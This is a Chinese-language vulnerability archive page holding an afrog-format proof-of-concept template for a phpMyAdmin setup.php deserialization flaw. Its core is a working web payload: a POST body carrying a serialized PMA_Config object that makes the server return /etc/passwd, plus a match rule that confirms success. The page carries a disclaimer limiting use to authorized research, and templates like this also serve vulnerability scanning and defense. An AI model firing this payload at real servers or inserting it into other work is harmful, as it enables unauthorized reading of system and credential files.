---
title: 'phpmyadmin-setup-deserialization: Phpmyadmin Setup Deserialization'
cve: ''
severity: 高危
type: ''
vendor: phpmyadmin
product: phpmyadmin
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/phpmyadmin-setup-deserialization.yaml
biupoc_url: https://poc.biu.life/ti/U9oSG3WPqHpTmOvG7qyCYBq6hGnoDf_bH5ektjI4vgcvcvTmwt2GkUjXJ1WepootkUNifLBcHr5o03IS18UtyqZg_XqR
references:
- https://beaglesecurity.com/blog/vulnerability/phpmyadmin-scripts.html
- https://www.fortiguard.com/encyclopedia/ips/49616
- https://support.alertlogic.com/hc/en-us/articles/360002868452-Web-Server-phpMyAdmin-setup-php-Code-Injection
- https://www.invicti.com/web-application-vulnerabilities/phpmyadmin-deserialization-of-untrusted-data-vulnerability-cve-2016-6620
- https://blog.csdn.net/weixin_43441387/article/details/108950012
- https://www.exploit-db.com/exploits/8921
- https://www.tenable.com/plugins/nessus/44324
- https://github.com/0xSojalSec/nuclei-templates-5/blob/main/CVE-2009-1151.yaml
- https://medium.com/@959652664/summary-and-analysis-of-penetration-testing-based-on-phpmyadmin-784896851cf9
---

# phpmyadmin-setup-deserialization: Phpmyadmin Setup Deserialization

> 数据来源：[BiuPoC](https://poc.biu.life/ti/U9oSG3WPqHpTmOvG7qyCYBq6hGnoDf_bH5ektjI4vgcvcvTmwt2GkUjXJ1WepootkUNifLBcHr5o03IS18UtyqZg_XqR) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：phpmyadmin
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Phpmyadmin Setup Deserialization Vulnerability

## PoC

```yaml
id: phpmyadmin-setup-deserialization

info:
  name: Phpmyadmin Setup Deserialization
  author: p0wd3r
  severity: high
  description: |-
    Phpmyadmin Setup Deserialization Vulnerability
  tags: phpmyadmin,deserialization
  created: 2023/10/13

rules:
  r0:
    request:
      method: POST
      path: /scripts/setup.php
      body: action=test&configuration=O:10:"PMA_Config":1:{s:6:"source",s:11:"/etc/passwd";}
    expression: response.status == 200 && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
expression: r0()
```

独立文件：[`pocs/2025/2025_phpmyadmin-setup-deserialization-phpmyadmin-setup-deserialization.yaml`](../../pocs/2025/2025_phpmyadmin-setup-deserialization-phpmyadmin-setup-deserialization.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/phpmyadmin-setup-deserialization.yaml
- https://beaglesecurity.com/blog/vulnerability/phpmyadmin-scripts.html
- https://www.fortiguard.com/encyclopedia/ips/49616
- https://support.alertlogic.com/hc/en-us/articles/360002868452-Web-Server-phpMyAdmin-setup-php-Code-Injection
- https://www.invicti.com/web-application-vulnerabilities/phpmyadmin-deserialization-of-untrusted-data-vulnerability-cve-2016-6620
- https://blog.csdn.net/weixin_43441387/article/details/108950012
- https://www.exploit-db.com/exploits/8921
- https://www.tenable.com/plugins/nessus/44324
- https://github.com/0xSojalSec/nuclei-templates-5/blob/main/CVE-2009-1151.yaml
- https://medium.com/@959652664/summary-and-analysis-of-penetration-testing-based-on-phpmyadmin-784896851cf9
